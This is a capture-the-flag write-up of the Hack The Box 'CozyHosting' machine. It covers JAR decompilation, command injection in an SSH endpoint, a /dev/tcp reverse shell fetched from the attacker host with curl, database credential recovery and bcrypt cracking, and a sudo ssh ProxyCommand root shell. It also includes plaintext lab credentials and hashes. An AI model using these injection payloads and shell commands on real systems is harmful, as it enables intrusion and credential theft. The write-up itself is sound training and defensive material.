# CozyHosting — Hack The Box Write-Up
![](images/1.png)
**Platform:** Hack The Box  
**Operating System:** Linux  
**Difficulty:** Easy  
**Points:** 20  

> **Lab note:** The IP addresses below have been changed for this rewritten example. Replace them with the attacker VPN address and target address assigned in your own HTB session before running the commands.
>
> - Attacker: `10.10.14.25`
> - Target: `10.10.11.245`
> - Target hostname: `cozyhosting.htb`

## Overview

CozyHosting is an Easy-rated Linux machine that exposes SSH and two HTTP services. The web application can be investigated through a Java archive hosted on the secondary HTTP service. Reviewing the application code reveals credentials and an unsafe SSH execution endpoint. The endpoint can be abused to obtain a foothold as the application account.

Further enumeration exposes PostgreSQL credentials and password hashes. Cracking the administrator hash reveals a password that is reused by the local `josh` account, allowing SSH access. Finally, `josh` is permitted to run the SSH client as root. Abusing its `ProxyCommand` option provides a root shell.

## 1. Reconnaissance

Start with a service and version scan against the target:

```console
┌──(iamwhoiam㉿stp369)-[~/HTB/CozyHosting]
└─$ nmap -sC -sV -oA scans/cozyhosting 10.10.11.245

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-07
Nmap scan report for 10.10.11.245
Host is up.

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://cozyhosting.htb
8000/tcp open  http    SimpleHTTPServer 0.6 (Python 3.10.12)
|_http-title: Directory listing for /

Service Info: OS: Linux
```

The scan identifies three open ports:

- **22/tcp:** SSH
- **80/tcp:** The main website, served through nginx
- **8000/tcp:** A Python HTTP server showing a directory listing

The web server redirects requests to `cozyhosting.htb`. Add the hostname to the local hosts file, using the target IP assigned to your session:

```console
┌──(iamwhoiam㉿stp369)-[~/HTB/CozyHosting]
└─$ echo "10.10.11.245 cozyhosting.htb" | sudo tee -a /etc/hosts
```

Browse to `http://cozyhosting.htb` and inspect the main application. Also visit `http://10.10.11.245:8000` to review the files exposed by the secondary service.

## 2. Inspecting the JAR file

The directory listing on port 8000 exposes a Java archive named `cloudhosting-0.0.1.jar`. Download it to the attacker machine for offline analysis:

```console
┌──(iamwhoiam㉿stp369)-[~/HTB/CozyHosting]
└─$ wget http://10.10.11.245:8000/cloudhosting-0.0.1.jar
```

A JAR file is essentially a ZIP archive containing compiled Java classes and application resources. We can inspect its contents with standard archive tools, or decompile the classes with [ JADX](https://github.com/skylot/jadx).

For example:

```console
┌──(iamwhoiam㉿stp369)-[~/HTB/CozyHosting]
└─$ jadx -d extracted cloudhosting-0.0.1.jar
```

Search the decompiled source for terms such as `password`, `login`, and `executessh`. One useful class is `FakeUser`, which contains a scheduled login operation:

```java
@Component
public class FakeUser {

    @Scheduled(timeUnit = TimeUnit.MINUTES, fixedDelay = 5)
    public void login() throws IOException {
        System.out.println("Logging in user ...");

        Runtime.getRuntime().exec(new String[] {
            "curl",
            "localhost:8080/login",
            "--request",
            "POST",
            "--header",
            "Content-Type: application/x-www-form-urlencoded",
            "--data-raw",
            "username=kanderson&password=MRdEQuv6~6P9",
            "-v"
        });
    }
}
```

This reveals a set of application credentials:

```text
Username: kanderson
Password: MRdEQuv6~6P9
```

Use these credentials to sign in to the website. After authentication, the application presents a dashboard with a form for making an SSH connection.

## 3. Finding command injection in the SSH feature

Inspect the dashboard form's HTML. It submits two parameters to the `/executessh` endpoint:

```html
<form action="/executessh" method="post">
    <input name="host" class="form-control" id="host">
    <input name="username" class="form-control" id="username">
    <button type="submit">Submit</button>
</form>
```

The JAR source code reveals how these values are processed. The relevant method constructs a shell command using the supplied username and host:

```java
@RequestMapping(method = {RequestMethod.POST}, path = {"/executessh"})
public void executeOverSsh(
        @RequestParam("username") String username,
        @RequestParam("host") String host,
        HttpServletResponse response) throws IOException {

    StringBuilder rbuilder = new StringBuilder("/admin?error=");

    try {
        validateHost(host);
        validateUserName(username);

        Process process = Runtime.getRuntime().exec(new String[] {
            "/bin/bash",
            "-c",
            String.format("ssh -o ConnectTimeout=1 %s@%s", username, host)
        });

        // Application processes the command's error output.
    } catch (Exception e) {
        // Error handling omitted.
    }
}

private void validateUserName(String username) {
    if (username.contains(" ")) {
        throw new IllegalArgumentException(
            "Username can't contain whitespaces!"
        );
    }
}
```

The host value is checked against a hostname pattern, but the username validation only rejects spaces. The application then inserts the username directly into a command passed to `/bin/bash -c`.

That creates a shell command injection opportunity through the `username` parameter.

### 3.1 Prepare a reverse-shell script

On the attacker machine, create a script that connects back to the listener. Use the attacker VPN address in the script:

```console
┌──(iamwhoiam㉿stp369)-[~/HTB/CozyHosting]
└─$ cat > rev.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.25/4242 0>&1
EOF
```

Make the script available over HTTP:

```console
┌──(iamwhoiam㉿stp369)-[~/HTB/CozyHosting]
└─$ python3 -m http.server 8000
```

In a separate terminal, start a listener:

```console
┌──(iamwhoiam㉿stp369)-[~/HTB/CozyHosting]
└─$ nc -lvnp 4242
```

### 3.2 Trigger the injection

The vulnerable endpoint can be reached by submitting a crafted username. The following is an example of the two-stage approach: first retrieve the script, then execute it.

```text
host=127.0.0.1
username=|curl${IFS}http://10.10.14.25:8000/rev.sh>/tmp/rev.sh#
```

Then submit a second request:

```text
host=127.0.0.1
username=|bash${IFS}/tmp/rev.sh#
```

`${IFS}` is used as a shell whitespace substitute because the application rejects literal spaces in the username field. The `#` comments out the remainder of the constructed SSH command.

When the second request is processed, the listener should receive a connection from the target.

```console
┌──(iamwhoiam㉿stp369)-[~/HTB/CozyHosting]
└─$ nc -lvnp 4242
listening on [any] 4242 ...
connect to [10.10.14.25] from (UNKNOWN) [10.10.11.245]

bash: cannot set terminal process group: Inappropriate ioctl for device
bash: no job control in this shell
app@cozyhosting:/app$
```

We now have command execution as the `app` user. Check the available home directories:

```bash
app@cozyhosting:/app$ ls -la /home
```

The output shows a home directory belonging to `josh`, which becomes relevant later.

## 4. Recovering database credentials

Continue reviewing the decompiled application files. The configuration contains PostgreSQL connection details:

```properties
spring.datasource.url=jdbc:postgresql://localhost:5432/cozyhosting
spring.datasource.username=postgres
spring.datasource.password=Vg&nvzAQ7XxR
```

These credentials may allow access to the local database from the foothold shell.

```bash
app@cozyhosting:/tmp$ psql -h localhost -U postgres -d cozyhosting -W
Password: Vg&nvzAQ7XxR
```

List the available tables:

```sql
cozyhosting=# \dt
```

The database contains `hosts` and `users` tables. Query the user records:

```sql
cozyhosting=# SELECT * FROM users;
```

The relevant records include password hashes for the `kanderson` and `admin` accounts:

```text
   name    |                           password                           | role
-----------+--------------------------------------------------------------+-------
 kanderson | $2a$10$E/Vcd9ecflmPudWeLSEIv.cvK6QjxjWlWXpij1NVNV3Mm6eH58zim | User
 admin     | $2a$10$SpKYdHLB0FOaT7n3x72wtuS0yR8uqqbNNpIPjUb2MZib3H9kVO8dm | Admin
```

The `admin` password hash uses bcrypt. Save it to a file on the attacker machine and attempt to crack it with John the Ripper:

```console
┌──(iamwhoiam㉿stp369)-[~/HTB/CozyHosting]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt admin.hash
```

John recovers the password:

```text
manchesterunited
```

## 5. SSH access as josh

The recovered password is also valid for the local `josh` account. Connect to the target over SSH:

```console
┌──(iamwhoiam㉿stp369)-[~/HTB/CozyHosting]
└─$ ssh josh@cozyhosting.htb
```

Enter the password when prompted:

```text
Password: manchesterunited
```

After logging in, retrieve the user flag:

```bash
josh@cozyhosting:~$ cat user.txt
```

This completes the user-level part of the machine.

## 6. Privilege escalation to root

Now enumerate the commands that `josh` is allowed to run with elevated privileges:

```bash
josh@cozyhosting:~$ sudo -l
```

The output shows:

```text
User josh may run the following commands on localhost:
    (root) /usr/bin/ssh *
```

The SSH client is permitted to run as root without restricting the arguments. Its `ProxyCommand` option can execute a command to establish the proxy connection.

GTFOBins documents an SSH-based method for obtaining a shell when SSH is allowed through sudo. In this lab, run:

```bash
josh@cozyhosting:~$ sudo /usr/bin/ssh -o ProxyCommand=';sh 0<&2 1>&2' x
```

Verify the effective user:

```bash
# whoami
root
```

Read the root flag:

```bash
# cat /root/root.txt
```
![](images/2.png)

We have now obtained root access and completed the machine.

## 7. Key takeaways

The CozyHosting machine demonstrates several common security weaknesses:

1. **Sensitive information in application packages:** Credentials embedded in a JAR file can be recovered through static analysis.
2. **OS command injection:** Passing untrusted input into a shell command without safe argument handling can expose remote command execution.
3. **Credential reuse:** A password recovered from an application database may also be valid for a local operating-system account.
4. **Password-hash cracking:** Weak or guessable passwords can be recovered from bcrypt hashes with a wordlist attack.
5. **Overly broad sudo permissions:** Allowing a user to run a powerful utility such as SSH with unrestricted arguments can lead to privilege escalation.

The central lesson is to avoid constructing shell commands from user-controlled input. Applications should use safe process APIs with separate arguments, strict validation, least-privilege service accounts, and carefully scoped sudo rules.

---


